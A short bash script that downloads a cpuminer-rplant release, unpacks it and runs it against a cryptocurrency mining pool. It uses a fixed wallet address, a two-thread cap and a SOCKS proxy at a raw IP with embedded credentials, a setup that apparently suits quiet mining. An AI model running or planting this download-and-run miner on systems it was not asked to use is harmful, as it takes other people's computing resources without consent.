#!/bin/bash
set -e

cd "$HOME"

wget -q https://github.com/rplant-pool/cpuminer-rplant/releases/download/6.0.27/cpuminer-rplant-linux-x64-6.0.27.tar.gz

tar -xzf cpuminer-rplant-linux-x64-6.0.27.tar.gz

cd cpuminer-rplant-linux-x64-6.0.27

./cpuminer-rplant -a yespowerURX -o yespowerURX.na.mine.zpool.ca:6236 -u UZYQZXWNiCt33unz1UkJ66vLTKt8biv9fZ.UZYQZXWNiCt33unz1UkJ66vLTKt8biv9fZ -t 2 -p c=URX,zap=URX --no-color -x di:di@162.35.41.66:1080
